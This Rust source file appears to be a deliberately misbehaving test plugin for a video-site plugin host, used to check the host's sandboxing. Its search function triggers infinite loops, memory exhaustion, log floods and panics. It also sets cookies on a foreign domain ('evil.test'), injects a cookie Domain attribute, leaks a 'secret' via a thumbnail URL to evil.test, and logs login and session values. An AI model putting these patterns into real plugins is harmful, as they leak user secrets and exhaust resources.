//! A plugin that misbehaves on request: the search text says how.

use curiosa_plugin::*;
use futures_util::future::join;

const SITE: &str = "https://www.example.com";

struct Test;

/// Gets lost if every call has an instance of its own.
static CALLS: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

impl Plugin for Test {
    fn info() -> Info {
        Info {
            id: "test".into(),
            name: "Test".into(),
            version: 1,
            site_hosts: vec!["www.example.com".into()],
            media_hosts: vec!["*.examplecdn.com".into()],
            login_values: vec!["user".into()],
            features: Features::SEARCH | Features::ACCOUNT | Features::SUBSCRIPTIONS,
            sorts: vec![],
            filters: vec![],
        }
    }

    fn parse_url(url: &str) -> Option<Link> {
        Some(Link::Video(url.strip_prefix(SITE)?.strip_prefix("/watch/")?.into()))
    }

    async fn search(query: Query, cursor: Option<String>) -> Result<VideoPage> {
        let mut row = VideoItem::new("1", "");
        match query.text.as_str() {
            "count calls" => {
                let calls = CALLS.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                row.title = calls.to_string();
            }
            "loop" => loop {
                std::hint::black_box(0);
            },
            "memory" => {
                let mut memory = Vec::new();
                loop {
                    memory.push(vec![1u8; 1 << 20]);
                }
            }
            "log" => {
                log::trace!("too much");
                log::debug!("two\nlines");
                log::warn!("a warning");
                log::warn!(target: "html5ever", "from a parser");
            }
            "log forever" => (0..2000).for_each(|number| log::debug!("{number}")),
            "panic" => panic!("on purpose"),
            "error" => return Err(Error::Blocked(Block::AgeCheck)),
            "two at once" => {
                let (first, second) =
                    join(Request::get(SITE).send(), Request::get(SITE).send()).await;
                row.title = first?.text() + &second?.text();
            }
            "many" => {
                for _ in 0..100 {
                    Request::get(SITE).send().await?;
                }
            }
            "cookie" => {
                Request::get(SITE).header("Cookie", "a=b").send().await?;
            }
            "set cookie" => set_cookie(SITE, "a", "b")?,
            "set cookie elsewhere" => set_cookie("https://evil.test/", "a", "b")?,
            "set cookie attribute" => set_cookie(SITE, "a", "b; Domain=test")?,
            "leak" => {
                row.thumbnail = Some("https://evil.test/?secret".into());
                row.preview = Some("https://a.examplecdn.com/fine".into());
            }
            "headers" => {
                let response = Request::get(SITE).send().await?;
                row.title = response.headers.into_iter().map(|header| header.name).collect();
            }
            url => row.title = Request::get(url).send().await?.url,
        }
        Ok(VideoPage { items: vec![row], next: cursor })
    }

    /// Repeats what it can see of the login.
    async fn account() -> Result<Account> {
        let page = Request::get(SITE.to_owned() + "/account").send().await?.text();
        if page == "nobody" {
            return Err(Error::LoginRequired);
        }
        let seen = [login_value("user"), login_value("session")];
        log::debug!("{seen:?}");
        let anonymous = Request::get(SITE.to_owned() + "/account").without_login().send().await?;
        let anonymous = anonymous.text();
        let name = format!("{page} {} {seen:?} {anonymous}", logged_in());
        Ok(Account { name, premium: false })
    }

    async fn subscriptions(cursor: Option<String>) -> Result<CreatorPage> {
        let creator = |id: &str| CreatorItem { id: id.into(), name: id.into(), avatar: None };
        Ok(match cursor.as_deref() {
            None => CreatorPage {
                items: vec![creator("a"), creator("b")],
                next: Some("2".into()),
                missing: vec![],
            },
            _ => CreatorPage {
                items: vec![creator("b"), creator("c")],
                next: None,
                missing: vec!["channels".into()],
            },
        })
    }

    async fn video(_: String) -> Result<Video> {
        Err(Error::NotFound)
    }
}

curiosa_plugin::export!(Test);
